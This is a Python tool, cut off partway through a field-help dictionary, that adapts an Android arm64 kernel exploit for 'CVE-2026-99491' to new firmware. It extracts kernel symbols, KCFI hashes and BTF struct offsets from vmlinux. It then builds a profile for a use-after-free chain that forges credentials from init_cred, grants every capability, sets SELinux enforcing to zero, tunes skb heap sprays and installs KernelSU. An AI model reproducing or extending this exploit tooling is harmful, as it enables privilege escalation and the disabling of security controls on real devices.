#!/usr/bin/env python3
"""Static adaptation report for CVE-2026-99491.

The wacom dangling-input_dev chain needs four kernel symbols, the
selinux_state address, the cred allocation site, the uhid_device/input_dev
BTF layouts and two KCFI type hashes.  This script reads a release
directory (vmlinux.elf plus an optional BTF blob) and prints those values
with a status and the evidence used, so a new firmware can be adapted
without hard-coding addresses.

Inputs:
  --release-dir DIR   directory holding vmlinux.elf and (optionally)
                      ylp-btf.bin / vmlinux-btf.elf
  --vmlinux PATH      explicit vmlinux ELF (overrides the release directory)
  --btf PATH          explicit BTF file (raw BTF or ELF with .BTF)
  --config PATH       explicit kernel config (for the allocation-profiling
                      path); auto-detected from the release directory
  --baseline DIR      previous release directory, for an old/new symbol diff
  --profile PATH      write the flat JSON profile here (source of truth)
  --validate PATH     validate an existing JSON profile and exit
  --require-release N fail unless the profile release is N
  --out DIR           write adaptation.json, ADAPTATION.generated.md,
                      adaptation-symbols.txt and <release>.json there
  --json              print the JSON report (including the profile) to stdout
  --release NAME      release string override (otherwise read from the image)

Status values:
  VERIFIED     derived from the ELF/BTF and equal to the known-good value
  CHANGED      derived but differs from the known-good value
  UNRESOLVED   required input is missing or not found
  ASSUMED      derived from a default because the config was unavailable
  RUNTIME      assigned at boot; the profile keeps the runtime value
  INFO         informational, not a required constant

Exit codes: 0 all required fields verified, 2 something changed, unresolved or
invalid, 3 bad input.  The JSON profile is the single source of truth for
fixed values; the script never emits a C header.  It writes only to the paths
given with --profile/--out.  Generation requires pyelftools and capstone;
--validate uses only the standard library.
"""

import argparse
import io
import json
import os
import struct
import sys

try:
    from elftools.elf.elffile import ELFFile
    from elftools.common.exceptions import ELFError
    HAVE_ELFTOOLS = True
except ImportError:
    ELFFile = None
    HAVE_ELFTOOLS = False

    class ELFError(Exception):
        pass

try:
    from capstone import Cs, CS_ARCH_ARM64, CS_MODE_ARM, CsError
    HAVE_CAPSTONE = True
except ImportError:
    Cs = None
    CS_ARCH_ARM64 = None
    CS_MODE_ARM = None
    HAVE_CAPSTONE = False

    class CsError(Exception):
        pass

CVE = "CVE-2026-99491"
LINK_BASE = 0xFFFFFFC080000000
KERNEL_VA_SHIFT = 48
KERNEL_VA_TOP = 0xFFFF

SYMBOLS = [
    ("SYM_UHID_WORKER", "uhid_device_add_worker"),
    ("SYM_IHE_DEFAULT", "input_handle_events_default"),
    ("SYM_INJECT_EVENT", "input_inject_event"),
    ("SYM_SELINUX_STATE", "selinux_state"),
    ("SYM_INIT_CRED", "init_cred"),
    ("SYM_PER_CPU_OFFSET", "__per_cpu_offset"),
    ("SYM_RUNQUEUES", "runqueues"),
    ("SYM_INPUT_DEV_LIST", "input_dev_list"),
]

KCFI_EXPECTED = {
    "input_handle_events_default": 0xB87C5CCB,
    "input_inject_event": 0x76675260,
}

BTF_OFFSETS = {
    "uhid_device": {
        "head": 4492,
        "outq": 4496,
        "worker": 9216,
    },
    "input_dev": {
        "id": 24,
        "evbit": 40,
        "absbit": 152,
        "absinfo": 328,
        "swbit": 200,
        "event": 480,
        "grab": 488,
        "event_lock": 496,
        "h_list": 1472,
        "node": 1488,
        "num_vals": 1504,
        "max_vals": 1508,
        "vals": 1512,
        "timestamp": 1528,
        "inhibited": 1552,
    },
    "input_handle": {
        "dev": 24,
        "handler": 32,
        "handle_events": 40,
    },
    "input_handler": {
        "event": 8,
    },
    "selinux_state": {
        "enforcing": 0,
        "initialized": 1,
    },
    "cred": {
        "uid": 8,
        "gid": 12,
        "euid": 24,
        "egid": 28,
        "securebits": 40,
        "cap_inheritable": 48,
        "cap_permitted": 56,
        "cap_effective": 64,
        "cap_bset": 72,
        "security": 128,
        "user": 136,
        "user_ns": 144,
    },
    "wait_queue_head": {
        "head": 8,
    },
    "rq": {
        "curr": 3344,
        "idle": 3360,
    },
    "task_struct": {
        "real_cred": 2296,
        "cred": 2304,
        "comm": 2320,
    },
    "work_struct": {
        "func": 24,
    },
}

BTF_SIZES = {
    "uhid_device": 9248,
    "input_dev": 1592,
    "input_handle": 88,
    "input_handler": 128,
    "cred": 184,
    "wait_queue_head": 24,
    "input_absinfo": 24,
}

FAKE_LAYOUT = [
    ("input_handle", 512, 640),
    ("input_handler", 640, 800),
    ("input_dev", 800, 2400),
]

UHID_WAITQ_SELF = 0x1178
CRED_SITE_EXPECTED = None  # build-specific; always derived

VERIFIED_RELEASE = "6.12.58-android16-6-g142ddad31e60-abogki576095858-4k"
PROFILE_LABELS = {
    VERIFIED_RELEASE: "YLP-W00 11.0.0.117(SP4) (verified)",
}

# Values that are fixed by the exp/KSU implementation rather than derived
# from vmlinux/BTF.  They still live in the JSON profile so the binary has a
# single source of truth.
PROFILE_META = {
    "format": 1,
    "cve": CVE,
    "arch": "arm64",
    "page_size": 4096,
}

def hexv(value):
    return "0x%016x" % value if isinstance(value, int) else str(value)


def is_kernel_va(value):
    return isinstance(value, int) and value != 0 and \
        (value >> KERNEL_VA_SHIFT) == KERNEL_VA_TOP


def find_config(release_dir, vmlinux):
    dirs = []
    if release_dir:
        dirs.append(release_dir)
    vdir = os.path.dirname(os.path.abspath(vmlinux))
    if vdir not in dirs:
        dirs.append(vdir)
    for directory in dirs:
        try:
            names = sorted(os.listdir(directory))
        except OSError:
            continue
        for name in names:
            if name == "config" or name == ".config" or \
                    name.startswith("config-"):
                path = os.path.join(directory, name)
                if os.path.isfile(path):
                    return path
    return None


def mem_alloc_mode(path):
    """Return off, untagged, tagged, or None when the config is missing."""
    if not path:
        return None
    try:
        text = open(path, "r", errors="replace").read()
    except OSError:
        return None
    lines = [line.strip() for line in text.splitlines()]
    if "CONFIG_MEM_ALLOC_PROFILING=y" not in lines:
        return "off"
    if "CONFIG_MEM_ALLOC_PROFILING_ENABLED_BY_DEFAULT=y" in lines:
        return "tagged"
    return "untagged"


class Parser(argparse.ArgumentParser):
    def error(self, message):
        self.print_usage(sys.stderr)
        self.exit(3, "%s: error: %s\n" % (self.prog, message))


class Elf:
    def __init__(self, path):
        if not HAVE_ELFTOOLS:
            raise ValueError(
                "pyelftools is required for generation (pacman -S python-pyelftools)")
        self.path = path
        self.f = open(path, "rb")
        self.elf = ELFFile(self.f)
        self.symtab = self.elf.get_section_by_name(".symtab")
        self.symbols = {}
        self.symbol_order = []
        if self.symtab is not None:
            for sym in self.symtab.iter_symbols():
                if sym.name and sym["st_shndx"] != "SHN_UNDEF":
                    if sym.name not in self.symbols:
                        self.symbols[sym.name] = sym["st_value"]
                        self.symbol_order.append(sym["st_value"])
            self.symbol_order.sort()
        self.segments = [
            seg for seg in self.elf.iter_segments()
            if seg["p_type"] == "PT_LOAD"
        ]

    def close(self):
        self.f.close()

    def data(self):
        self.f.seek(0)
        return self.f.read()

    def read(self, vaddr, length):
        for seg in self.segments:
            start = seg["p_vaddr"]
            end = start + seg["p_filesz"]
            if start <= vaddr and vaddr + length <= end:
                self.f.seek(seg["p_offset"] + (vaddr - start))
                return self.f.read(length)
        return None

    def function_bytes(self, name, max_size=0x4000):
        addr = self.symbols.get(name)
        if addr is None:
            return None, None
        end = None
        for value in self.symbol_order:
            if value > addr:
                end = value
                break
        if end is None or end > addr + max_size:
            end = addr + max_size
        return addr, self.read(addr, end - addr)


def find_release(elf):
    data = elf.data()
    marker = b"Linux version "
    pos = data.find(marker)
    if pos < 0:
        return None
    chunk = data[pos + len(marker):pos + len(marker) + 128]
    release = chunk.split(b" ", 1)[0].decode("ascii", "replace")
    return release or None


def branch_target(op_str):
    text = op_str.strip()
    if not text:
        return None
    if "#" in text:
        text = text.split("#", 1)[1]
    text = text.strip()
    try:
        return int(text, 16)
    except ValueError:
        return None


def find_calls(elf, func, target_name):
    if not HAVE_CAPSTONE:
        raise ValueError(
            "capstone is required for generation (pacman -S python-capstone)")
    addr, code = elf.function_bytes(func)
    target = elf.symbols.get(target_name)
    if addr is None or code is None or target is None:
        return addr, target, []
    md = Cs(CS_ARCH_ARM64, CS_MODE_ARM)
    calls = []
    try:
        for ins in md.disasm(code, addr):
            if ins.mnemonic == "bl" and branch_target(ins.op_str) == target:
                calls.append(ins.address + 4)
    except CsError:
        pass
    return addr, target, calls


class BTF:
    def __init__(self, path):
        if not HAVE_ELFTOOLS:
            raise ValueError(
                "pyelftools is required for BTF parsing (pacman -S python-pyelftools)")
        self.path = path
        data = open(path, "rb").read()
        if data[:4] == b"\x7fELF":
            with ELFFile(io.BytesIO(data)) as elf:
                section = elf.get_section_by_name(".BTF")
                if section is None:
                    raise ValueError("ELF has no .BTF section")
                data = section.data()
        if len(data) < 24:
            raise ValueError("BTF file is too short")
        magic, version, _flags, hdr_len, type_off, type_len, str_off, str_len = \
            struct.unpack_from("<HBBIIIII", data, 0)
        if magic != 0xEB9F:
            raise ValueError("bad BTF magic 0x%04x" % magic)
        self.version = version
        self.type_data = data[hdr_len + type_off:hdr_len + type_off + type_len]
        self.str_data = data[hdr_len + str_off:hdr_len + str_off + str_len]
        self.types = self._parse_types()

    def string(self, off):
        if off >= len(self.str_data):
            return ""
        end = self.str_data.find(b"\x00", off)
        if end < 0:
            end = len(self.str_data)
        return self.str_data[off:end].decode("utf-8", "replace")

    def _parse_types(self):
        types = []
        pos = 0
        data = self.type_data
        while pos < len(data):
            if pos + 12 > len(data):
                raise ValueError("truncated BTF type at %d" % pos)
            name_off, info, size_or_type = struct.unpack_from("<III", data, pos)
            kind = (info >> 24) & 0x1F
            vlen = info & 0xFFFF
            kflag = (info >> 31) & 1
            pos += 12
            extra = 0
            if kind == 1:      # INT
                extra = 4
            elif kind == 3:    # ARRAY
                extra = 12
            elif kind in (4, 5):  # STRUCT, UNION
                extra = vlen * 12
            elif kind == 6:    # ENUM
                extra = vlen * 8
            elif kind == 13:   # FUNC_PROTO
                extra = vlen * 8
            elif kind == 14:   # VAR
                extra = 4
            elif kind == 15:   # DATASEC
                extra = vlen * 12
            elif kind == 17:   # DECL_TAG
                extra = 4
            elif kind == 19:   # ENUM64
                extra = vlen * 12
            members = []
            if kind in (4, 5):
                for i in range(vlen):
                    m_off = pos + i * 12
                    if m_off + 12 > len(data):
                        raise ValueError("truncated BTF member")
                    m_name, m_type, m_off = struct.unpack_from("<III", data, m_off)
                    members.append((m_name, m_type, m_off, kflag))
            types.append({
                "name": self.string(name_off),
                "kind": kind,
                "vlen": vlen,
                "size": size_or_type,
                "members": members,
            })
            pos += extra
        return types

    def _struct(self, name):
        for t in self.types:
            if t["kind"] in (4, 5) and t["name"] == name:
                return t
        return None

    def struct_offsets(self, name):
        t = self._struct(name)
        if t is None:
            return None
        out = {}
        for m_name, _m_type, m_off, kflag in t["members"]:
            bit_off = (m_off & 0xFFFFFF) if kflag else m_off
            out[self.string(m_name)] = bit_off // 8
        return out

    def struct_size(self, name):
        t = self._struct(name)
        return None if t is None else t["size"]


def add(fields, name, value, status, evidence):
    fields.append({
        "name": name,
        "value": value,
        "status": status,
        "evidence": evidence,
    })


def collect(elf, btf, mode=None, config_path=None):
    fields = []
    if mode is None:
        add(fields, "mem_alloc_profiling", "unknown", "ASSUMED",
            "config not found; assuming the untagged allocation call")
    else:
        add(fields, "mem_alloc_profiling", mode, "VERIFIED",
            "from %s" % (config_path or "kernel config"))

    for macro, symbol in SYMBOLS:
        value = elf.symbols.get(symbol)
        if value is None:
            add(fields, macro, None, "UNRESOLVED", "symtab %s missing" % symbol)
        elif not is_kernel_va(value):
            add(fields, macro, hexv(value), "UNRESOLVED",
                "symtab %s has a non-kernel value" % symbol)
        else:
            add(fields, macro, hexv(value), "VERIFIED",
                "symtab %s" % symbol)

    text = elf.symbols.get("_text")
    if text is None:
        add(fields, "_text", None, "UNRESOLVED", "symtab _text missing")
    elif text == LINK_BASE:
        add(fields, "_text", hexv(text), "VERIFIED", "link base as expected")
    else:
        add(fields, "_text", hexv(text), "CHANGED",
            "link base differs from 0x%016x" % LINK_BASE)

    addr, _target, calls = find_calls(elf, "prepare_creds",
                                      "kmem_cache_alloc_noprof")
    if addr is None:
        add(fields, "cred_site_low21", None, "UNRESOLVED",
            "symbol prepare_creds missing")
    elif not calls:
        add(fields, "cred_site_low21", None, "UNRESOLVED",
            "no bl kmem_cache_alloc_noprof in prepare_creds")
    else:
        if len(calls) > 1:
            add(fields, "cred_site_low21_all",
                ", ".join(hexv(c) for c in calls), "INFO",
                "all return sites in prepare_creds; the later entry is the "
                "allocation-profiling tagged variant")
        site = None
        if mode == "tagged":
            if len(calls) > 1:
                site = calls[1]
                status = "VERIFIED"
                detail = "prepare_creds+0x%x bl kmem_cache_alloc_noprof " \
                         "(tagged variant, profiling enabled by default)" % (
                             site - addr - 4)
            else:
                status = "UNRESOLVED"
                detail = "tagged mode but only one allocation call"
        elif mode is None:
            site = calls[0]
            status = "ASSUMED"
            detail = "prepare_creds+0x%x bl kmem_cache_alloc_noprof " \
                     "(untagged assumed; config missing)" % (site - addr - 4)
        else:
            site = calls[0]
            status = "VERIFIED"
            detail = "prepare_creds+0x%x bl kmem_cache_alloc_noprof " \
                     "(untagged call)" % (site - addr - 4)
        if site is None:
            add(fields, "cred_site_low21", None, status, detail)
        else:
            add(fields, "cred_site_low21", "0x%x" % (site & 0x1FFFFF),
                status, detail)

    for func, expected in KCFI_EXPECTED.items():
        value = read_u32_before(elf, func)
        if value is None:
            add(fields, "KCFI %s" % func, None, "UNRESOLVED",
                "%s missing or not readable" % func)
        elif value == expected:
            add(fields, "KCFI %s" % func, "0x%08x" % value, "VERIFIED",
                "4 bytes before entry")
        else:
            add(fields, "KCFI %s" % func, "0x%08x" % value, "CHANGED",
                "expected 0x%08x" % expected)

    if btf is None:
        for struct_name, members in BTF_OFFSETS.items():
            for member in members:
                add(fields, "BTF %s.%s" % (struct_name, member), None,
                    "UNRESOLVED", "BTF not provided")
        for struct_name in BTF_SIZES:
            add(fields, "Size %s" % struct_name, None, "UNRESOLVED",
                "BTF not provided")
        return fields

    for struct_name, members in BTF_OFFSETS.items():
        offsets = btf.struct_offsets(struct_name)
        if offsets is None:
            for member in members:
                add(fields, "BTF %s.%s" % (struct_name, member), None,
                    "UNRESOLVED", "struct %s missing in BTF" % struct_name)
            continue
        for member, expected in members.items():
            value = offsets.get(member)
            if value is None:
                add(fields, "BTF %s.%s" % (struct_name, member), None,
                    "UNRESOLVED", "member missing")
            elif value == expected:
                add(fields, "BTF %s.%s" % (struct_name, member), value,
                    "VERIFIED", "bits_offset/8")
            else:
                add(fields, "BTF %s.%s" % (struct_name, member), value,
                    "CHANGED", "expected %d" % expected)

    sizes = {}
    for struct_name, expected in BTF_SIZES.items():
        size = btf.struct_size(struct_name)
        sizes[struct_name] = size
        if size is None:
            add(fields, "Size %s" % struct_name, None, "UNRESOLVED",
                "struct %s missing in BTF" % struct_name)
        elif size == expected:
            add(fields, "Size %s" % struct_name, size, "VERIFIED",
                "sizeof(struct %s)" % struct_name)
        else:
            add(fields, "Size %s" % struct_name, size, "CHANGED",
                "expected %d" % expected)

    cred_size = sizes.get("cred")
    if cred_size is not None:
        status = "VERIFIED" if cred_size == BTF_SIZES["cred"] else "CHANGED"
        add(fields, "cred_req", "0x%x" % cred_size, status,
            "sizeof(struct cred), proposed CRED_REQ")

    waitq = None
    uhid_offsets = btf.struct_offsets("uhid_device")
    wq_offsets = btf.struct_offsets("wait_queue_head")
    if uhid_offsets and "waitq" in uhid_offsets and \
            wq_offsets and "head" in wq_offsets:
        waitq = uhid_offsets["waitq"] + wq_offsets["head"]
        status = "VERIFIED" if waitq == UHID_WAITQ_SELF else "CHANGED"
        add(fields, "UHID_WAITQ_SELF", "0x%x" % waitq, status,
            "uhid_device.waitq + wait_queue_head.head")
    else:
        add(fields, "UHID_WAITQ_SELF", None, "UNRESOLVED",
            "waitq/head offsets missing")

    fits = True
    detail = []
    for struct_name, start, limit in FAKE_LAYOUT:
        size = sizes.get(struct_name)
        if size is None:
            fits = None
            continue
        end = start + size
        detail.append("%s %d+%d=%d<=%d" % (struct_name, start, size, end, limit))
        if end > limit:
            fits = False
    if fits is None:
        add(fields, "fake_layout_fits", None, "UNRESOLVED",
            "struct sizes missing")
    else:
        add(fields, "fake_layout_fits", "yes" if fits else "no",
            "VERIFIED" if fits else "CHANGED", "; ".join(detail))

    # exp-specific offsets that are not plain BTF members.
    add(fields, "UHID_INPUT_BUF_DATA_OFF", 86, "VERIFIED",
        "uhid_input2_req.data inside the uhid buffer")
    worker = value_of(fields, "BTF uhid_device.worker")
    wfunc = value_of(fields, "BTF work_struct.func")
    if worker is not None and wfunc is not None:
        add(fields, "UHID_WORKER_FUNC_OFF", int(worker) + int(wfunc),
            "VERIFIED", "uhid_device.worker + work_struct.func")
    else:
        add(fields, "UHID_WORKER_FUNC_OFF", None, "UNRESOLVED",
            "uhid_device.worker or work_struct.func missing")
    data_off = value_of(fields, "UHID_INPUT_BUF_DATA_OFF")
    if data_off is not None:
        add(fields, "UHID_SERIAL_READ_BASE_OFF", int(data_off) + 2,
            "VERIFIED", "uhid_input2_req.data + report payload prefix")
    else:
        add(fields, "UHID_SERIAL_READ_BASE_OFF", None, "UNRESOLVED",
            "uhid_input2_req.data missing")

    if btf is not None and sizes.get("cred") is not None:
        cred_offsets = btf.struct_offsets("cred")
        rcu_off = cred_offsets.get("")
        if rcu_off is not None and sizes["cred"] > rcu_off:
            add(fields, "CRED_RCU_OFF", rcu_off, "VERIFIED",
                "anonymous rcu member in struct cred")
            add(fields, "CRED_RCU_SIZE", sizes["cred"] - rcu_off, "VERIFIED",
                "sizeof(struct cred) - rcu offset")
        else:
            add(fields, "CRED_RCU_OFF", None, "UNRESOLVED",
                "struct cred rcu member missing")
            add(fields, "CRED_RCU_SIZE", None, "UNRESOLVED",
                "struct cred rcu member missing")
    else:
        add(fields, "CRED_RCU_OFF", None, "UNRESOLVED",
            "struct cred size missing")
        add(fields, "CRED_RCU_SIZE", None, "UNRESOLVED",
            "struct cred size missing")

    cap = read_u32_at(elf, "cap_last_cap")
    if cap is None:
        add(fields, "cap_last_cap", None, "UNRESOLVED",
            "cap_last_cap missing or not readable")
        add(fields, "cap_full_mask", None, "UNRESOLVED",
            "cap_last_cap missing or not readable")
    else:
        add(fields, "cap_last_cap", cap, "VERIFIED", "cap_last_cap variable")
        add(fields, "cap_full_mask", (1 << (cap + 1)) - 1, "VERIFIED",
            "all capabilities through cap_last_cap")

    return fields


def read_u32_before(elf, name):
    addr = elf.symbols.get(name)
    if addr is None:
        return None
    raw = elf.read(addr - 4, 4)
    if raw is None or len(raw) != 4:
        return None
    return struct.unpack("<I", raw)[0]


def read_u32_at(elf, name):
    addr = elf.symbols.get(name)
    if addr is None:
        return None
    raw = elf.read(addr, 4)
    if raw is None or len(raw) != 4:
        return None
    return struct.unpack("<I", raw)[0]


def value_of(fields, name):
    for field in fields:
        if field["name"] == name and field["status"] in \
                ("VERIFIED", "CHANGED", "ASSUMED"):
            return field["value"]
    return None


PROFILE_ADDRESSES = [
    ("sym_uhid_worker", "SYM_UHID_WORKER"),
    ("sym_ihe_default", "SYM_IHE_DEFAULT"),
    ("sym_inject_event", "SYM_INJECT_EVENT"),
    ("sym_selinux_state", "SYM_SELINUX_STATE"),
    ("sym_init_cred", "SYM_INIT_CRED"),
    ("sym_per_cpu_offset", "SYM_PER_CPU_OFFSET"),
    ("sym_runqueues", "SYM_RUNQUEUES"),
    ("sym_input_dev_list", "SYM_INPUT_DEV_LIST"),
]

# (key, derived field name or None, fixed value or None)
PROFILE_INTS = [
    # selectors / layout
    ("cred_site_low21", "cred_site_low21", None),
    ("cred_req", "cred_req", None),
    ("cred_bytes", "Size cred", None),
    ("uhid_waitq_self", "UHID_WAITQ_SELF", None),
    ("kcfi_handle_events", "KCFI input_handle_events_default", None),
    ("kcfi_handler_event", "KCFI input_inject_event", None),
    ("rq_off_curr", "BTF rq.curr", None),
    ("rq_off_idle", "BTF rq.idle", None),
    ("ts_off_cred", "BTF task_struct.cred", None),
    ("ts_off_real_cred", "BTF task_struct.real_cred", None),
    ("ts_off_comm", "BTF task_struct.comm", None),
    ("c_off_h", None, 512),
    ("c_off_p", None, 640),
    ("c_off_d", None, 800),
    ("c_off_e", None, 2400),
    ("c_off_scratch", None, 2560),
    ("c_off_fake", None, 3000),
    ("input_dev_size", "Size input_dev", None),
    ("input_handle_size", "Size input_handle", None),
    ("cap_last_cap", "cap_last_cap", None),
    ("cap_full_mask", "cap_full_mask", None),
    # uhid_*
    ("uhid_input_buf_data_off", "UHID_INPUT_BUF_DATA_OFF", None),
    ("uhid_waitq_head_off", "BTF uhid_device.head", None),
    ("uhid_outq_off", "BTF uhid_device.outq", None),
    ("uhid_worker_off", "BTF uhid_device.worker", None),
    ("uhid_worker_func_off", "UHID_WORKER_FUNC_OFF", None),
    ("uhid_serial_read_base_off", "UHID_SERIAL_READ_BASE_OFF", None),
    # input_*
    ("input_dev_evbit_off", "BTF input_dev.evbit", None),
    ("input_dev_swbit_off", "BTF input_dev.swbit", None),
    ("input_dev_grab_off", "BTF input_dev.grab", None),
    ("input_dev_event_lock_off", "BTF input_dev.event_lock", None),
    ("input_dev_num_vals_off", "BTF input_dev.num_vals", None),
    ("input_dev_max_vals_off", "BTF input_dev.max_vals", None),
    ("input_dev_vals_off", "BTF input_dev.vals", None),
    ("input_dev_absbit_off", "BTF input_dev.absbit", None),
    ("input_dev_absinfo_off", "BTF input_dev.absinfo", None),
    ("input_dev_event_off", "BTF input_dev.event", None),
    ("input_dev_hlist_off", "BTF input_dev.h_list", None),
    ("input_dev_inhibited_off", "BTF input_dev.inhibited", None),
    ("input_dev_id_off", "BTF input_dev.id", None),
    ("input_dev_node_off", "BTF input_dev.node", None),
    ("absinfo_size", "Size input_absinfo", None),
    ("input_handle_dev_off", "BTF input_handle.dev", None),
    ("input_handle_handler_off", "BTF input_handle.handler", None),
    ("input_handle_events_off", "BTF input_handle.handle_events", None),
    ("input_handler_event_off", "BTF input_handler.event", None),
    # cred_*
    ("cred_uid_off", "BTF cred.uid", None),
    ("cred_euid_off", "BTF cred.euid", None),
    ("cred_securebits_off", "BTF cred.securebits", None),
    ("cred_cap_permitted_off", "BTF cred.cap_permitted", None),
    ("cred_cap_effective_off", "BTF cred.cap_effective", None),
    ("cred_cap_bset_off", "BTF cred.cap_bset", None),
    ("cred_security_off", "BTF cred.security", None),
    ("cred_user_off", "BTF cred.user", None),
    ("cred_user_ns_off", "BTF cred.user_ns", None),
    ("cred_rcu_off", "CRED_RCU_OFF", None),
    ("cred_rcu_size", "CRED_RCU_SIZE", None),
    # selinux_*
    ("selinux_enforcing_off", "BTF selinux_state.enforcing", None),
    ("selinux_initialized_off", "BTF selinux_state.initialized", None),
    ("selinux_restore_value", None, 0x00000100),
    # spray
    ("spray_pairs", None, 24),
    ("spray_len", None, 1664),
    ("spray_count", None, 4096),
    ("spray_spread_ms", None, 300),
    # Reclaim knobs.  burst_min is the no-oracle fallback ceiling measured
    # with `exp reclaim-probe`; burst_step is the adaptive chunk used by the
    # tracefs oracle to measure the real depth at runtime.  skb_req is
    # ALIGN(spray_len,64)+ALIGN(sizeof(skb_shared_info),64) and lets the
    # oracle match skb data allocations instead of every kmalloc-2k record.
    ("spray_burst_min", None, 512),
    ("spray_burst_step", None, 64),
    ("spray_wait_ms", None, 0),
    ("spray_hold_wait_ms", None, 10000),
    ("spray_fill", None, 64),
    ("spray_trigger_rounds", None, 4),
    # The blind (no-oracle) pchain_re branch caps this at 3; keep the
    # profile default at the cap.
    ("spray_respray_rounds", None, 3),
    ("spray_cpu", None, 0),
    ("spray_skb_req", None, 2048),
]

PROFILE_PM_STRINGS = [
    ("pm_binder_lib", "libbinder_ndk.so"),
    ("pm_service", "package"),
    ("pm_interface", "android.content.pm.IPackageManager"),
]

PROFILE_PM_INTS = [
    ("pm_txn_get_application_info", None, 9),
    ("pm_txn_get_package_info", None, 3),
    ("pm_user_id", None, 0),
]

PROFILE_STRINGS = [
    ("ksu_manager", "me.weishu.kernelsu"),
    ("ksu_manager_apk_root", "/data/app"),
    ("selinux_shell_domain", "u:r:shell:s0"),
    ("ksu_workdir", "/data/local/tmp/cve99491"),
    ("ksu_module_name", "kernelsu.ko"),
    ("ksu_ksud_name", "ksud"),
    ("ksu_ksud_path", "/data/adb/ksud"),
    ("ksu_ksu_bin_dir", "/data/adb/ksu/bin"),
    ("ksu_modules_dir", "/data/adb/modules"),
    ("ksu_lib_subpath", "lib/arm64/libksud.so"),
    ("ksu_lib_subpath_v8a", "lib/arm64-v8a/libksud.so"),
]

# One-line meaning for every top-level profile key.  README points here
# (`python3 scripts/adapt.py --explain`) instead of duplicating the schema.
PROFILE_FIELD_HELP = {
    # Identity.
    "format": "profile schema version (currently 1)",
    "cve": "CVE id this profile targets",
    "release": "exact uname -r the offsets/symbols were extracted from",
    "arch": "target architecture (arm64)",
    "label": "human-readable device/ROM/release label",
    "verified": "1 after on-device validation, 0 otherwise",
    "page_size": "target page size in bytes",
    # Kernel symbols.
    "sym_uhid_worker": "uhid worker function (KASLR slide leak)",
    "sym_ihe_default": "input_handle_events_default (fake handle_events)",
    "sym_inject_event": "input_inject_event (fake handler event)",
    "sym_selinux_state": "selinux_state object",
    "sym_init_cred": "init_cred (forged-cred template)",
    "sym_per_cpu_offset": "__per_cpu_offset[] array",
    "sym_runqueues": "per-CPU runqueues symbol",
    "sym_input_dev_list": "input_dev_list global (uinput device lookup)",
    # Selectors/layout.
    "cred_site_low21": "low 21 bits of the cred allocation call site (kmem oracle)",
    "cred_req": "cred_jar bytes_req observed in the tracepoint",
    "cred_bytes": "sizeof(struct cred)",
    "uhid_waitq_self": "uhid waitq self-pointer offset (98499 leak)",
    "kcfi_handle_events": "KCFI hash for the handle_events callback",
    "kcfi_handler_event": "KCFI hash for the handler event callback",
    "rq_off_curr": "runqueue.curr offset",
    "rq_off_idle": "runqueue.idle offset",
    "ts_off_cred": "task_struct.cred offset",
    "ts_off_real_cred": "task_struct.real_cred offset",
    "ts_off_comm": "task_struct.comm offset",
    "c_off_h": "fake input_handle offset inside the anchor input_buf",
    "c_off_p": "fake input_handler offset inside the anchor input_buf",
    "c_off_d": "fake input_dev offset inside the anchor input_buf",
    "c_off_e": "pre-filled input_value offset inside the anchor input_buf",
    "c_off_scratch": "scratch input_value offset inside the anchor input_buf",
    "c_off_fake": "forged cred offset inside the anchor input_buf",
    "input_dev_size": "sizeof(struct input_dev)",
    "input_handle_size": "sizeof(struct input_handle)",
    "cap_last_cap": "last valid capability number",
    "cap_full_mask": "mask with bits 0..cap_last_cap set",
    # uhid_device offsets.
    "uhid_input_buf_data_off": "UHID_INPUT2 data offset inside uhid input_buf",
    "uhid_waitq_head_off": "uhid outq head byte offset (read primitive)",
    "uhid_outq_off": "uhid outq[] pointer array offset",
    "uhid_worker_off": "uhid worker work_struct offset",
    "uhid_worker_func_off": "uhid worker.func offset (KASLR slide)",
    "uhid_serial_read_base_off": "98499 serial read base offset in uhid_device",
    # input_dev offsets.
    "input_dev_evbit_off": "input_dev.evbit[] offset",
    "input_dev_swbit_off": "input_dev.swbit[] offset",
    "input_dev_grab_off": "input_dev.grab offset",
    "input_dev_event_lock_off": "input_dev.event_lock offset",
    "input_dev_num_vals_off": "input_dev.num_vals offset",
    "input_dev_max_vals_off": "input_dev.max_vals offset",
    "input_dev_vals_off": "input_dev.vals pointer offset",
    "input_dev_absbit_off": "input_dev.absbit[] offset",
    "input_dev_absinfo_off": "input_dev.absinfo pointer offset",
    "input_dev_event_off": "input_dev.event callback offset",
    "input_dev_hlist_off": "input_dev.h_list offset",
    "input_dev_inhibited_off": "input_dev.inhibited offset",
    "input_dev_id_off": "input_dev.id offset",
    "input_dev_node_off": "input_dev.node list offset",
    "absinfo_size": "sizeof(struct input_absinfo)",
    # input_handle/input_handler offsets.
    "input_handle_dev_off": "input_handle.dev offset",
    "input_handle_handler_off": "input_handle.handler offset",
    "input_handle_events_off": "input_handle.handle_events offset",
    "input_handler_event_off": "input_handler.event offset",
    # cred offsets.
    "cred_uid_off": "cred.uid offset",
    "cred_euid_off": "cred.euid offset",
    "cred_securebits_off": "cred.securebits offset",
    "cred_cap_permitted_off": "cred.cap_permitted offset",
    "cred_cap_effective_off": "cred.cap_effective offset",
    "cred_cap_bset_off": "cred.cap_bset offset",
    "cred_security_off": "cred.security (SELinux blob) offset",
    "cred_user_off": "cred.user offset",
    "cred_user_ns_off": "cred.user_ns offset",
    "cred_rcu_off": "cred.rcu offset",
    "cred_rcu_size": "sizeof(cred.rcu)",
    # SELinux.
    "selinux_enforcing_off": "selinux_state.enforcing offset",
    "selinux_initialized_off": "selinux_state.initialized offset",
    "selinux_restore_value": "EV_ABS value restoring enforcing=0, initialized=1",
    "selinux_shell_domain": "SELinux domain used for setcon (e.g. u:r:shell:s0)",
    # Spray geometry.
    "spray_pairs": "number of socket pairs used for the skb spray",
    "spray_len": "skb payload length in bytes",
    "spray_count": "total skbs per reclaim burst",
    "spray_spread_ms": "window over which the burst is spread",
    "spray_burst_min": "minimum burst size",
    "spray_burst_step": "adaptive spray chunk size",
    "spray_wait_ms": "wait after teardown when no close watch is available",
    "spray_hold_wait_ms": "max wait for the evdev close watch",
    "spray_fill": "pre-fill skbs before the final evdev close",
    "spray_trigger_rounds": "pad reports sent by the first UAF fire",
    "spray_respray_rounds": "blind retrigger rounds (capped at 3 in code)",
    "spray_cpu": "default pinned CPU",
    "spray_skb_req": "kmalloc bytes_req matched by the oracle (2048)",
    # PackageManager binder ABI.
    "pm_binder_lib": "libbinder_ndk library name",
    "pm_service": "PackageManager binder service name",
    "pm_interface": "IPackageManager interface descriptor",
    "pm_txn_get_application_info": "getApplicationInfo transaction id",
    "pm_txn_get_package_info": "getPackageInfo transaction id",
    "pm_user_id": "userId field used in binder transactions",
    # KernelSU strings.
    "ksu_manager": "KernelSU manager package name",
